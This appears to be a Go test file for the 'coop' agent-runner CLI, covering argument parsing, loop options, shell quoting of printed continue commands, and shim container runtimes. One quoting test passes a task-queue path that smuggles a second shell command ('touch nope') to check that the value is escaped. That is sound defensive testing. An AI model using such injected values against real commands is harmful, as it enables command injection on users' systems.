package cli

import (
	"cmp"
	"context"
	"encoding/json"
	"errors"
	"io"
	"os"
	"os/exec"
	"path/filepath"
	"reflect"
	"slices"
	"strconv"
	"strings"
	"syscall"
	"testing"
	"time"

	"github.com/AndrewDryga/coop/internal/box"
	"github.com/AndrewDryga/coop/internal/forkspace"
	"github.com/AndrewDryga/coop/internal/shellword"
	"github.com/AndrewDryga/coop/internal/testutil/gitrepo"
	"github.com/AndrewDryga/coop/internal/testutil/wait"

	"github.com/AndrewDryga/coop/internal/acpctl"
	agents "github.com/AndrewDryga/coop/internal/agent"
	"github.com/AndrewDryga/coop/internal/config"
	"github.com/AndrewDryga/coop/internal/egress"
	"github.com/AndrewDryga/coop/internal/preset"
	"github.com/AndrewDryga/coop/internal/project"
	"github.com/AndrewDryga/coop/internal/runtime"
	"github.com/AndrewDryga/coop/internal/scaffold"
	"github.com/AndrewDryga/coop/internal/tasks"
	"github.com/AndrewDryga/coop/internal/ui"
)

// coop's "--" separator must be consumed, not forwarded to the agent: `coop claude -- -p x` must
// reach the agent as `-p x`, not `-- -p x` (which the agent reads as positional, dropping the flag).
// Before it the agent gets its own grammar for -p; after it, everything stays verbatim.
func TestAgentArgs(t *testing.T) {
	for _, c := range []struct {
		agent    string
		in, want []string
	}{
		{"claude", []string{"-p", "x"}, []string{"-p", "x"}},                           // no --: unchanged
		{"claude", []string{"--", "-p", "x"}, []string{"-p", "x"}},                     // leading -- stripped
		{"claude", []string{"a", "--", "b", "--", "c"}, []string{"a", "b", "--", "c"}}, // only the first
		{"claude", []string{"--"}, []string{}},                                         // lone --
		{"antigravity", []string{"-p", "x"}, []string{"-p", "x"}},
		{"grok", []string{"-p", "x"}, []string{"-p", "x"}},
		{"codex", []string{"-p", "x"}, []string{"exec", "--", "x"}}, // Codex's spelling
		{"codex", []string{"-p", "x", "--", "--json"}, []string{"exec", "--json", "--", "x"}},
		{"codex", []string{"--", "-p", "work"}, []string{"-p", "work"}},         // Codex's own flag
		{"npm", []string{"-p", "x", "--", "test"}, []string{"-p", "x", "test"}}, // not an agent
	} {
		if got := agentArgs(c.agent, c.in); !slices.Equal(got, c.want) {
			t.Errorf("agentArgs(%s, %q) = %q, want %q", c.agent, c.in, got, c.want)
		}
	}
}

func TestResolveWorkAgentKeepsBarePresetTargetInMixedLadder(t *testing.T) {
	repo := t.TempDir()
	dir := filepath.Join(repo, ".agent", "presets", "bare")
	if err := os.MkdirAll(dir, 0o755); err != nil {
		t.Fatal(err)
	}
	if err := os.WriteFile(filepath.Join(dir, "preset.yaml"), []byte("lead: {agent: claude}\n"), 0o644); err != nil {
		t.Fatal(err)
	}
	a := &app{cfg: &config.Config{RepoOverride: repo, ConfigDir: t.TempDir()}}

	agent, p, targets, err := a.resolveWorkAgent([]string{"bare", "codex:gpt-5.6-sol/xhigh"})
	if err != nil {
		t.Fatal(err)
	}
	if agent != "claude" || p == nil || p.Name != "bare" {
		t.Fatalf("resolved lead = (%q, %+v), want bare preset led by claude", agent, p)
	}
	want := []string{"claude", "codex:gpt-5.6-sol/xhigh"}
	if len(targets) != len(want) {
		t.Fatalf("resolved targets = %v, want %v", targets, want)
	}
	for i, target := range targets {
		if got := target.String(); got != want[i] {
			t.Errorf("resolved target[%d] = %q, want %q", i, got, want[i])
		}
	}
}

func TestParseLoopArgs(t *testing.T) {
	// --peer is pre-extracted by cmdLoop (see TestExtractPeer), so parseLoopArgs never sees it — it
	// resolves the who-runs positional (a target OR a preset name) + the boolean flags only.
	cases := []struct {
		args            []string
		def             bool // the loop.yaml preflight.enabled default
		wantAgent       string
		wantModel       string
		wantPreset      string
		wantAccount     string
		wantDebug       bool
		wantPreflight   bool
		wantNoMCP       bool
		wantMaxTasks    int
		wantReviewOnly  bool
		wantErr         bool
		wantOptionError bool
	}{
		{args: nil},
		{args: []string{"codex"}, wantAgent: "codex"},
		{args: []string{"claude"}, wantAgent: "claude"},
		{args: []string{"antigravity"}, wantAgent: "antigravity"},
		{args: []string{"grok"}, wantAgent: "grok"},
		{args: []string{"--debug-on-fail"}, wantDebug: true},
		{args: []string{"--max-tasks", "1"}, wantMaxTasks: 1},
		{args: []string{"codex", "--max-tasks", "3"}, wantAgent: "codex", wantMaxTasks: 3},
		{args: []string{"--max-tasks"}, wantErr: true},
		{args: []string{"--max-tasks", "0"}, wantErr: true},
		{args: []string{"--max-tasks", "-1"}, wantErr: true},
		{args: []string{"--max-tasks", "many"}, wantErr: true},
		{args: []string{"--max-tasks", "1", "--max-tasks", "2"}, wantErr: true},
		// --review-only takes no task from the queue, so a task limit beside it is refused in either order.
		{args: []string{"--review-only"}, wantReviewOnly: true},
		{args: []string{"claude", "--review-only", "--no-mcp"}, wantAgent: "claude", wantNoMCP: true, wantReviewOnly: true},
		{args: []string{"--review-only", "--max-tasks", "1"}, wantErr: true},
		{args: []string{"--max-tasks=1", "--review-only"}, wantErr: true},
		{args: []string{"--once"}, wantErr: true},
		{args: []string{"antigravity", "--debug"}, wantErr: true},   // --debug is not a known flag → error
		{args: []string{"--debug-on-fail", "codex"}, wantErr: true}, // a who must LEAD; a trailing positional errors
		// A bare non-target word is a PRESET NAME now (not an unknown-token error).
		{args: []string{"frontier"}, wantPreset: "frontier"},
		{args: []string{"frontier", "--preflight"}, wantPreset: "frontier", wantPreflight: true},
		// preflight: default off, --preflight turns it on, --no-preflight overrides a default-on.
		{args: []string{"--preflight"}, wantPreflight: true},
		{args: []string{"codex", "--preflight"}, wantAgent: "codex", wantPreflight: true},
		{def: true, wantPreflight: true},                                    // preflight.enabled default
		{args: []string{"--no-preflight"}, def: true, wantPreflight: false}, // flag overrides default-on
		// The two preflight options contradict each other in either order; repeating one is harmless.
		{args: []string{"--no-preflight", "--preflight"}, wantErr: true},
		{args: []string{"--preflight", "--no-preflight"}, def: true, wantErr: true},
		{args: []string{"--preflight", "--preflight"}, wantPreflight: true},
		// --no-mcp: this run's boxes mount no MCP (the committed form is loop.yaml mcp: false).
		{args: []string{"--no-mcp"}, wantNoMCP: true},
		{args: []string{"claude", "--no-mcp", "--preflight"}, wantAgent: "claude", wantPreflight: true, wantNoMCP: true},
		// The model/account ride the target; --model/--credential are unexpected args (error).
		{args: []string{"codex:gpt-5"}, wantAgent: "codex", wantModel: "gpt-5"},
		{args: []string{"claude:opus-4.8@work"}, wantAgent: "claude", wantModel: "opus-4.8", wantAccount: "work"},
		{args: []string{"--model", "haiku"}, wantErr: true, wantOptionError: true},
		{args: []string{"claude", "--model", "opus"}, wantErr: true, wantOptionError: true},
		{args: []string{"claude", "--credential", "work"}, wantErr: true, wantOptionError: true},
	}
	for _, c := range cases {
		tg, hasTarget, ps, debug, preflight, noMCP, maxTasks, reviewOnly, err := parseLoopArgs(c.args, c.def)
		if (err != nil) != c.wantErr {
			t.Errorf("parseLoopArgs(%v) err=%v, wantErr=%v", c.args, err, c.wantErr)
			continue
		}
		if c.wantOptionError && (!strings.Contains(err.Error(), "Unknown option") || !strings.Contains(err.Error(), `for "coop loop"`)) {
			t.Errorf("option %v lacks loop remedy: %v", c.args, err)
		}
		if !c.wantErr && (tg.Provider != c.wantAgent || tg.Model != c.wantModel || ps != c.wantPreset || debug != c.wantDebug || preflight != c.wantPreflight || noMCP != c.wantNoMCP || maxTasks != c.wantMaxTasks || reviewOnly != c.wantReviewOnly) {
			t.Errorf("parseLoopArgs(%v, def=%v) = (provider=%q model=%q preset=%q debug=%v preflight=%v noMCP=%v maxTasks=%d reviewOnly=%v), want (%q, %q, %q, %v, %v, %v, %d, %v)",
				c.args, c.def, tg.Provider, tg.Model, ps, debug, preflight, noMCP, maxTasks, reviewOnly, c.wantAgent, c.wantModel, c.wantPreset, c.wantDebug, c.wantPreflight, c.wantNoMCP, c.wantMaxTasks, c.wantReviewOnly)
		}
		if !c.wantErr {
			var accounts []string
			if c.wantAccount != "" {
				accounts = []string{c.wantAccount}
			}
			if hasTarget != (c.wantAgent != "") || !slices.Equal(tg.Accounts, accounts) {
				t.Errorf("parseLoopArgs(%v) target/account = %v/%v, want %v/%v", c.args, hasTarget, tg.Accounts, c.wantAgent != "", accounts)
			}
		}
	}
}

// Contradictory preflight options are rejected input, not a silent last-one-wins.
func TestLoopRejectsContradictoryPreflightOptions(t *testing.T) {
	a := &app{cfg: &config.Config{ConfigDir: t.TempDir(), RepoOverride: t.TempDir()}}
	code, err := a.cmdLoop([]string{"claude", "--no-preflight", "--preflight"})
	want := "\n✗ Cannot combine \"--no-preflight\" and \"--preflight\" in \"coop loop\"\n\n  Help: coop help loop\n"
	if code != 2 || err == nil {
		t.Fatalf("contradictory preflight options = (%d, %v), want exit 2", code, err)
	}
	if got := usageBlock(t, err); got != want {
		t.Fatalf("refusal =\n%q\nwant\n%q", got, want)
	}
}

// A review-only run takes no task from the queue, so a task limit beside it is rejected input, in
// either order, before anything is prepared.
func TestLoopRejectsReviewOnlyWithATaskLimit(t *testing.T) {
	want := "\n✗ Cannot combine \"--review-only\" and \"--max-tasks\" in \"coop loop\"\n\n  Help: coop help loop\n"
	for _, args := range [][]string{
		{"claude", "--review-only", "--max-tasks", "1"},
		{"claude", "--max-tasks=1", "--review-only"},
	} {
		a := &app{cfg: &config.Config{ConfigDir: t.TempDir(), RepoOverride: t.TempDir()}}
		code, err := a.cmdLoop(args)
		if code != 2 || err == nil {
			t.Fatalf("coop loop %v = (%d, %v), want exit 2", args, code, err)
		}
		if got := usageBlock(t, err); got != want {
			t.Fatalf("coop loop %v refusal =\n%q\nwant\n%q", args, got, want)
		}
	}
}

// A review-only run with no review to settle says so before it looks for a container runtime or
// builds an image. The runtime here writes down every call and then fails, and an image check or
// build can only go through it, so an empty record shows that neither ran. A pending-review record,
// a completion window a killed process left (the loop's start recovers it into review subjects), a
// task named with --review-task, or a window record the check cannot read each leave the run to
// the loop, which looks for the runtime first.
func TestLoopReviewOnlyWithNothingPendingStopsBeforeTheRuntime(t *testing.T) {
	hermeticGit(t)
	const completed = "2026-11-28-completed"
	// fixture is a repository whose queue holds one todo task and one completed one that no review
	// covers yet, and an app signed in to claude whose runtime records its calls in calls.
	fixture := func(t *testing.T) (a *app, repo, root, calls string) {
		t.Helper()
		repo, git := gitrepo.NewCommitted(t)
		if err := os.WriteFile(filepath.Join(repo, ".gitignore"), []byte(".agent/\n"), 0o600); err != nil {
			t.Fatal(err)
		}
		git("add", ".gitignore")
		git("commit", "-q", "-m", "ignore the queue")
		root = filepath.Join(repo, ".agent", "tasks")
		for _, id := range []string{"2026-11-28-queued", completed} {
			dir := filepath.Join(root, tasks.StateTodo, id)
			if err := os.MkdirAll(dir, 0o700); err != nil {
				t.Fatal(err)
			}
			if err := os.WriteFile(filepath.Join(dir, "task.md"), []byte("# "+id+"\n\n- [x] work verified\n"), 0o600); err != nil {
				t.Fatal(err)
			}
		}
		if err := os.WriteFile(filepath.Join(repo, "work.txt"), []byte("work\n"), 0o600); err != nil {
			t.Fatal(err)
		}
		git("add", "work.txt")
		git("commit", "-q", "-m", "work\n\nCoop-Task: "+completed)
		item, ok, err := tasks.CurrentTask(root, completed)
		if err != nil || !ok {
			t.Fatalf("task = %+v, %v, %v", item, ok, err)
		}
		if err := tasks.CompleteTrustedTask(repo, root, item); err != nil {
			t.Fatal(err)
		}
		calls = filepath.Join(t.TempDir(), "runtime-calls")
		shim := filepath.Join(t.TempDir(), "runtime")
		if err := os.WriteFile(shim, []byte("#!/bin/sh\necho \"$*\" >> "+strconv.Quote(calls)+"\nexit 1\n"), 0o755); err != nil {
			t.Fatal(err)
		}
		cfg := &config.Config{ConfigDir: t.TempDir(), RepoOverride: repo, RuntimeName: shim}
		signInCred(t, cfg, "claude", "default")
		return &app{cfg: cfg}, repo, root, calls
	}
	run := func(t *testing.T, a *app, args ...string) (code int, out string, err error) {
		t.Helper()
		out = captureStderr(t, func() { code, err = a.cmdLoop(append([]string{"claude", "--review-only"}, args...)) })
		return code, out, err
	}
	t.Run("nothing pending", func(t *testing.T) {
		a, _, root, calls := fixture(t)
		code, out, err := run(t, a, "--preflight")
		if code != 0 || err != nil || out != "No final review is pending.\n" {
			t.Fatalf("review-only with nothing pending = (%d, %v), output %q; want exit 0 and the one line", code, err, out)
		}
		if recorded, readErr := os.ReadFile(calls); !errors.Is(readErr, os.ErrNotExist) {
			t.Errorf("the runtime ran before the answer: %q, %v", recorded, readErr)
		}
		for id, state := range map[string]string{"2026-11-28-queued": tasks.StateTodo, completed: tasks.StateDone} {
			if current, ok, err := tasks.CurrentTask(root, id); err != nil || !ok || current.State != state {
				t.Errorf("task %s = %+v, %v, %v; want it left in %s", id, current, ok, err, state)
			}
		}
	})
	for _, tc := range []struct {
		name    string
		prepare func(t *testing.T, repo, root string)
		args    []string
	}{
		{"a pending-review record", func(t *testing.T, repo, root string) {
			plan, err := tasks.NewPendingReviewPlan(repo, []string{root}, forkspace.GitOut(repo, "rev-parse", "HEAD~1"), "digest", "coop loop claude",
				tasks.PendingReviewStage{Targets: []string{"claude@default"}, Writes: "tasks"}, 3, false, tasks.PendingReviewStage{}, false)
			if err != nil {
				t.Fatal(err)
			}
			if err := tasks.EnrollExistingPendingReviews(repo, []string{root}, []string{completed}, plan); err != nil {
				t.Fatal(err)
			}
		}, nil},
		{"a completion window its owner left", func(t *testing.T, _, root string) {
			windows, err := tasks.BeginCompletionWindows([]string{root})
			if err != nil {
				t.Fatal(err)
			}
			if err := windows.Abandon(); err != nil { // what a killed process leaves
				t.Fatal(err)
			}
		}, nil},
		{"a task named with --review-task", func(*testing.T, string, string) {}, []string{"--review-task", completed}},
		{"a window record it cannot read", func(t *testing.T, _, root string) {
			name, err := tasks.CompletionWindowIndexName(root)
			if err != nil {
				t.Fatal(err)
			}
			registry, err := tasks.OpenLeaseAuthorityRoot()
			if err != nil {
				t.Fatal(err)
			}
			defer registry.Close()
			if err := tasks.AtomicWriteTaskFile(registry, name, []byte("not a record\n")); err != nil {
				t.Fatal(err)
			}
		}, nil},
	} {
		t.Run(tc.name, func(t *testing.T) {
			a, repo, root, calls := fixture(t)
			tc.prepare(t, repo, root)
			code, out, err := run(t, a, tc.args...)
			if code != -1 || err == nil || !strings.Contains(err.Error(), "isn't a usable container runtime") {
				t.Fatalf("review-only = (%d, %v), want the loop's runtime check to refuse this runtime\n%s", code, err, out)
			}
			if recorded, readErr := os.ReadFile(calls); readErr != nil || string(recorded) != "--version\n" {
				t.Errorf("runtime calls = %q, %v; want the runtime check's one", recorded, readErr)
			}
			if strings.Contains(out, "No final review is pending") {
				t.Errorf("the run answered before the loop could look:\n%s", out)
			}
		})
	}
}

// A loop outside Git refuses before it prepares anything: the runtime here is one that does not
// exist, so reaching the runtime check first would report that instead of the folder's problem.
func TestLoopChecksForGitBeforePreparing(t *testing.T) {
	hermeticGit(t)
	cfg := &config.Config{ConfigDir: t.TempDir(), RepoOverride: t.TempDir(), RuntimeName: "coop-test-missing-runtime"}
	signInCred(t, cfg, "claude", "default")
	a := &app{cfg: cfg}
	var code int
	var err error
	out := captureStderr(t, func() { code, err = a.cmdLoop([]string{"claude", "--no-preflight"}) })
	if code != 1 || err == nil {
		t.Fatalf("loop outside Git = (%d, %v), want exit 1", code, err)
	}
	if !strings.Contains(out, "This folder is not a Git repository.") {
		t.Fatalf("loop outside Git did not name the folder's problem first:\n%s\nerr: %v", out, err)
	}
}

// --review-task names a completed task. An ID that names none is input to correct before the loop
// prepares anything, and the refusal shows how to list what can be named, in the selected queues.
func TestLoopResolvesReviewTasksBeforeStarting(t *testing.T) {
	cfg := &config.Config{ConfigDir: t.TempDir(), RepoOverride: t.TempDir()}
	signInCred(t, cfg, "claude", "default")
	for _, task := range []struct{ queue, state, id string }{
		{".agent/tasks", tasks.StateDone, "2026-11-01-shipped"},
		{".agent/tasks", tasks.StateInProgress, "2026-11-02-open"},
		{"web/.agent/tasks", tasks.StateDone, "2026-11-01-shipped"},
	} {
		dir := filepath.Join(cfg.RepoOverride, task.queue, task.state, task.id)
		if err := os.MkdirAll(dir, 0o700); err != nil {
			t.Fatal(err)
		}
		if err := os.WriteFile(filepath.Join(dir, "task.md"), []byte("# "+task.id+"\n"), 0o600); err != nil {
			t.Fatal(err)
		}
	}
	refused := func(id, listing string) string {
		return "\n✗ No completed task matches \"" + id + "\"\n\n" +
			"  See completed tasks: " + listing + "\n" +
			"  Help:                coop help loop\n"
	}
	for _, tc := range []struct {
		name string
		args []string
		want string
	}{
		{"unknown", []string{"claude", "--review-task", "nosuch"}, refused("nosuch", "coop tasks ls --done --all")},
		{"unfinished", []string{"claude", "--review-task", "2026-11-02-open"}, refused("2026-11-02-open", "coop tasks ls --done --all")},
		{"selected queue", []string{"claude", "--tasks", ".agent/tasks", "--review-task", "nosuch"},
			refused("nosuch", "coop tasks ls --done --all --tasks .agent/tasks")},
		{"in two queues", []string{"claude", "--tasks", ".agent/tasks", "--tasks", "web/.agent/tasks", "--review-task", "2026-11-01-shipped"},
			"\n✗ Task \"2026-11-01-shipped\" is in more than one task queue\n\n      Choose its queue with --tasks <path>.\n\n  Help: coop help loop\n"},
	} {
		t.Run(tc.name, func(t *testing.T) {
			code, err := (&app{cfg: cfg}).cmdLoop(tc.args)
			if code != 2 || err == nil {
				t.Fatalf("cmdLoop(%q) = (%d, %v), want exit 2", tc.args, code, err)
			}
			if got := usageBlock(t, err); got != tc.want {
				t.Fatalf("refusal =\n%q\nwant\n%q", got, tc.want)
			}
		})
	}
	t.Run("completed", func(t *testing.T) {
		// A deterministic later prerequisite proves the ID passed without detecting a host runtime.
		if err := os.WriteFile(filepath.Join(cfg.RepoOverride, ".agent", "project.yaml"), []byte("review_task_sentinel: true\n"), 0o600); err != nil {
			t.Fatal(err)
		}
		_, err := (&app{cfg: cfg}).cmdLoop([]string{"claude", "--tasks", ".agent/tasks", "--review-task", "2026-11-01-shipped"})
		if err == nil || !strings.Contains(err.Error(), "review_task_sentinel") {
			t.Fatalf("a completed task did not pass validation: %v", err)
		}
	})
}

// The same folder must read alike in every command co:op prints, whichever package writes it.
func TestPrintedCommandsQuoteAWordTheSameWay(t *testing.T) {
	for _, word := range []string{"it's", "a=b", "100%", "a:b/c", "=ls"} {
		want, ok := ui.ShellWord(word)
		if got, err := loopContinueCommand(agents.Target{}, false, "", []string{word}, nil, nil, networkFlags{}); !ok || err != nil || got != "coop loop --tasks "+want {
			t.Errorf("the loop prints %q (%v), want the word as %s", got, err, want)
		}
		if got := agents.RunCommand(word); got != "coop "+want {
			t.Errorf("an account's command is %q, want the word as %s", got, want)
		}
	}
}

func TestLoopContinueCommandPreservesExplicitQueues(t *testing.T) {
	target, err := agents.ParseTarget("claude:opus@personal")
	if err != nil {
		t.Fatal(err)
	}
	got, err := loopContinueCommand(target, true, "", []string{
		".agent/tasks",
		"apps/customer portal/.agent/tasks",
		"queue'; touch nope; '",
	}, nil, nil, networkFlags{})
	want := "coop loop claude:opus@personal --tasks .agent/tasks --tasks 'apps/customer portal/.agent/tasks' --tasks 'queue'\\''; touch nope; '\\'''"
	if err != nil || got != want {
		t.Fatalf("continue command = %q (%v), want %q", got, err, want)
	}
	if got, err := loopContinueCommand(agents.Target{}, false, "frontier", []string{"api/.agent/tasks"}, nil, nil, networkFlags{}); err != nil || got != "coop loop frontier --tasks api/.agent/tasks" {
		t.Fatalf("preset continuation = %q (%v)", got, err)
	}
	if got, err := loopContinueCommand(agents.Target{}, false, "", nil, nil, nil, networkFlags{}); err != nil || got != "coop loop" {
		t.Fatalf("default continuation = %q (%v)", got, err)
	}
	// zsh refuses an unquoted [1m] with "no matches found", so a model with brackets is quoted.
	bracketed, err := agents.ParseTarget("claude:sonnet[1m]")
	if err != nil {
		t.Fatal(err)
	}
	if got, err := loopContinueCommand(bracketed, true, "", nil, nil, nil, networkFlags{}); err != nil || got != "coop loop 'claude:sonnet[1m]'" {
		t.Fatalf("bracketed-model continuation = %q (%v)", got, err)
	}
}

// A pasted Continue line resumes under the same network policy: a resume that dropped an
// --allow-domain host would run boxes that cannot reach it.
func TestLoopContinueCommandRepeatsTheNetworkFlags(t *testing.T) {
	launch := []string{"claude", "--egress", "filtered", "--allow-domain", "proxy.golang.org", "--tasks", ".agent/tasks",
		"--allow-domain", "repo.hex.pm", "--egress-rules", "my rules.yaml"}
	network, rest, err := extractNetworkFlags(loopCommand, launch)
	if err != nil {
		t.Fatal(err)
	}
	target, err := agents.ParseTarget(rest[0])
	if err != nil {
		t.Fatal(err)
	}
	rules, err := filepath.Abs("my rules.yaml")
	if err != nil {
		t.Fatal(err)
	}
	got, err := loopContinueCommand(target, true, "", []string{".agent/tasks"}, nil, nil, network)
	want := "coop loop claude --tasks .agent/tasks --egress filtered --allow-domain proxy.golang.org --allow-domain repo.hex.pm --egress-rules " + shellword.Quote(rules)
	if err != nil || got != want {
		t.Fatalf("continue command = %q (%v), want %q", got, err, want)
	}
	if !strings.HasSuffix(got, "'") {
		t.Errorf("the rules path with a space was not quoted: %q", got)
	}

	network, _, err = extractNetworkFlags(loopCommand, []string{"claude", "--tasks", ".agent/tasks"})
	if err != nil {
		t.Fatal(err)
	}
	if got, err := loopContinueCommand(target, true, "", []string{".agent/tasks"}, nil, nil, network); err != nil || got != "coop loop claude --tasks .agent/tasks" {
		t.Fatalf("continue command without network flags = %q (%v)", got, err)
	}
}

// A pasted Continue line keeps every option that changes what the loop does. Before, it dropped
// --peer, so the resumed loop ran without its peer and the cost digest lost every consult.
func TestLoopContinueCommandKeepsPeersAndLoopOptions(t *testing.T) {
	for _, tc := range []struct {
		name             string
		args             []string
		preflightDefault bool
		want             string
	}{
		{"peers and options", []string{"claude:haiku@personal", "--peer", "codex", "--peer", "antigravity:gemini-3.1-pro/high",
			"--no-mcp", "--no-preflight", "--debug-on-fail", "--max-tasks", "1"}, true,
			"coop loop claude:haiku@personal --peer codex --peer antigravity:gemini-3.1-pro/high --no-mcp --no-preflight --debug-on-fail"},
		{"preflight that loop.yaml leaves off", []string{"claude", "--preflight"}, false, "coop loop claude --preflight"},
		// The next run reads loop.yaml's preflight again, so repeating the same choice adds nothing.
		{"preflight loop.yaml already enables", []string{"claude", "--preflight"}, true, "coop loop claude"},
		// Like --max-tasks, --review-only is this run's alone: continuing means the whole loop.
		{"review-only", []string{"claude", "--review-only", "--no-mcp"}, false, "coop loop claude --no-mcp"},
	} {
		t.Run(tc.name, func(t *testing.T) {
			peerVals, rest, err := extractPeer(loopCommand, tc.args)
			if err != nil {
				t.Fatal(err)
			}
			peers, err := resolvePeerTargets(loopCommand, peerVals, agents.Names())
			if err != nil {
				t.Fatal(err)
			}
			target, hasTarget, presetName, debugOnFail, preflight, noMCP, _, _, err := parseLoopArgs(rest, tc.preflightDefault)
			if err != nil {
				t.Fatal(err)
			}
			got, err := loopContinueCommand(target, hasTarget, presetName, nil, peers,
				continueOptions(noMCP, preflight, tc.preflightDefault, debugOnFail), networkFlags{})
			if err != nil || got != tc.want {
				t.Fatalf("continue command = %q (%v), want %q", got, err, tc.want)
			}
		})
	}
}

// The loop stops at a launch refused before the agent started and returns the refusal, so the person
// reads its cause, the same line `coop claude` prints for it, and the run exits 1.
func TestALoopLaunchRefusalPrintsItsCause(t *testing.T) {
	refusal := errors.Join(&box.LaunchRefused{Err: errors.New("legacy writer mount cannot be resolved")})
	var code int
	out := captureStderr(t, func() { code = reportExit(1, refusal) })
	if out != "✗ legacy writer mount cannot be resolved\n" || code != 1 {
		t.Fatalf("refused loop = exit %d, %q", code, out)
	}
}

func recordingRuntime(t *testing.T, recorder string) runtime.Runtime {
	t.Helper()
	shim := filepath.Join(t.TempDir(), "runtime")
	script := "#!/bin/sh\nprintf '%s\\n' \"$*\" >> " + strconv.Quote(recorder) + "\n"
	if err := os.WriteFile(shim, []byte(script), 0o755); err != nil {
		t.Fatal(err)
	}
	return runtime.Runtime{Name: shim}
}

func composeUpRuntime(t *testing.T, services []string, serviceExit int) runtime.Runtime {
	t.Helper()
	shim := filepath.Join(t.TempDir(), "runtime")
	var script strings.Builder
	script.WriteString("#!/bin/sh\ncase \"$*\" in\n  *\"config --services\"*)\n")
	for _, service := range services {
		script.WriteString("    printf '%s\\n' " + strconv.Quote(service) + "\n")
	}
	if serviceExit != 0 {
		script.WriteString("    exit " + strconv.Itoa(serviceExit) + "\n")
	}
	script.WriteString("    ;;\nesac\n")
	if err := os.WriteFile(shim, []byte(script.String()), 0o755); err != nil {
		t.Fatal(err)
	}
	return runtime.Runtime{Name: shim}
}

// Image IDs as Docker writes them, for the images the build and recycle tests run boxes on.
var (
	sharedBaseBefore = "sha256:" + strings.Repeat("a", 64) // the shared base before a rebuild
	sharedBaseAfter  = "sha256:" + strings.Repeat("b", 64) // the same tag after it
	ownProjectImage  = "sha256:" + strings.Repeat("c", 64) // a project's own image, untouched by it
)

// runningBox is one box the boxesShim reports as running, with the image it really runs.
type runningBox struct {
	id, image  string
	supervised bool
}

// boxesShim answers like Docker on a host where boxes are running in several projects. The tag a
// build produces names before until the shim runs a build and after from then on; each running box
// reports the image it really runs. Every call is traced. queryFails breaks the box listing, and
// removing the box named rmFails fails.
type boxesShim struct {
	before, after string
	boxes         []runningBox
	queryFails    bool
	rmFails       string
}

func (s boxesShim) build(t *testing.T) (runtime.Runtime, string) {
	t.Helper()
	dir := t.TempDir()
	trace, built := filepath.Join(dir, "trace"), filepath.Join(dir, "built")
	var script strings.Builder
	script.WriteString("#!/bin/sh\nprintf '%s\\n' \"$*\" >> " + strconv.Quote(trace) + "\nfor last; do :; done\ncase \"$*\" in\n")
	script.WriteString("  'info --format'*) echo linux/aarch64 ;;\n")
	script.WriteString("  build*) echo '[Build output]'; : > " + strconv.Quote(built) + " ;;\n")
	script.WriteString("  'image inspect --format {{.Id}} '*)\n")
	script.WriteString("    if [ -e " + strconv.Quote(built) + " ]; then id='" + s.after + "'; else id='" + s.before + "'; fi\n")
	script.WriteString("    [ -n \"$id\" ] || exit 1\n    echo \"$id\" ;;\n")
	script.WriteString("  'image inspect --format {{len .RepoTags}} '*) echo 1 ;;\n")
	script.WriteString("  'ps -q --filter label=coop=box')\n")
	if s.queryFails {
		script.WriteString("    echo 'daemon query broke' >&2; exit 42 ;;\n")
	} else {
		for _, b := range s.boxes {
			script.WriteString("    echo '" + b.id + "'\n")
		}
		script.WriteString("    ;;\n")
	}
	// Docker answers a supervised-label query too, so a recycle that selects by that label alone
	// shows up here as the removal of a box on some other image.
	script.WriteString("  'ps -q --filter label=coop.supervised=1'|'ps -q -a --filter label=coop.supervised=1')\n")
	for _, b := range s.boxes {
		if b.supervised {
			script.WriteString("    echo '" + b.id + "'\n")
		}
	}
	script.WriteString("    ;;\n")
	script.WriteString("  'container inspect '*)\n    case \"$last\" in\n")
	for _, b := range s.boxes {
		supervised := ""
		if b.supervised {
			supervised = box.LabelOn
		}
		script.WriteString("      '" + b.id + "') echo '[\"" + b.id + "\",\"" + b.image + "\",\"" + supervised + "\"]' ;;\n")
	}
	script.WriteString("      *) exit 1 ;;\n    esac ;;\n")
	script.WriteString("  'rm -f '*) [ \"$last\" != '" + s.rmFails + "' ] || { echo 'container remove broke' >&2; exit 43; } ;;\n")
	script.WriteString("esac\nexit 0\n")
	shim := filepath.Join(dir, "docker")
	if err := os.WriteFile(shim, []byte(script.String()), 0o755); err != nil {
		t.Fatal(err)
	}
	return runtime.Runtime{Name: shim}, trace
}

// removedBoxes lists the containers the traced runtime was asked to remove, in order.
func removedBoxes(t *testing.T, trace string) []string {
	t.Helper()
	data, err := os.ReadFile(trace)
	if err != nil && !os.IsNotExist(err) {
		t.Fatal(err)
	}
	var removed []string
	for _, line := range strings.Split(string(data), "\n") {
		if id, ok := strings.CutPrefix(line, "rm -f "); ok {
			removed = append(removed, id)
		}
	}
	return removed
}

// sessionsInTwoProjects is a host where the shared base runs an editor session and a loop in this
// project and an editor session in another project without a Dockerfile, while a third project
// runs its own image.
var sessionsInTwoProjects = []runningBox{
	{id: "atlas-editor", image: sharedBaseBefore, supervised: true},
	{id: "atlas-loop", image: sharedBaseBefore},
	{id: "harbor-editor", image: sharedBaseBefore, supervised: true},
	{id: "kiln-editor", image: ownProjectImage, supervised: true},
	{id: "kiln-loop", image: ownProjectImage},
}

func TestRecycleBoxesDistinguishesNoMatchFromFailure(t *testing.T) {
	replaced := []string{sharedBaseBefore}
	t.Run("no match", func(t *testing.T) {
		rt, trace := boxesShim{}.build(t)
		a := &app{rt: rt, rtSet: true}
		supervised, others, recycleErr := a.recycleBoxes("", replaced)
		if recycleErr != nil || supervised != 0 || others != 0 || len(removedBoxes(t, trace)) != 0 {
			t.Fatalf("empty recycle = (%d, %d, %v), want a quiet zero", supervised, others, recycleErr)
		}
	})

	t.Run("only boxes on a replaced image", func(t *testing.T) {
		rt, trace := boxesShim{boxes: sessionsInTwoProjects}.build(t)
		a := &app{rt: rt, rtSet: true}
		supervised, others, recycleErr := a.recycleBoxes("", replaced)
		if recycleErr != nil {
			t.Fatal(recycleErr)
		}
		if supervised != 2 || others != 1 {
			t.Errorf("recycle = (%d supervised, %d other), want (2, 1)", supervised, others)
		}
		if removed := removedBoxes(t, trace); !slices.Equal(removed, []string{"atlas-editor", "harbor-editor"}) {
			t.Errorf("removed %q, want only the editor sessions on the replaced image", removed)
		}
	})

	t.Run("query failure happens before removal", func(t *testing.T) {
		rt, trace := boxesShim{boxes: sessionsInTwoProjects, queryFails: true}.build(t)
		a := &app{rt: rt, rtSet: true}
		_, _, recycleErr := a.recycleBoxes("", replaced)
		if recycleErr == nil || !strings.Contains(recycleErr.Error(), "daemon query broke") ||
			!strings.Contains(recycleErr.Error(), "did not respond while listing") {
			t.Fatalf("query failure error = %v; want the step and the runtime diagnostic", recycleErr)
		}
		if removed := removedBoxes(t, trace); len(removed) != 0 {
			t.Fatalf("query failure removed %q", removed)
		}
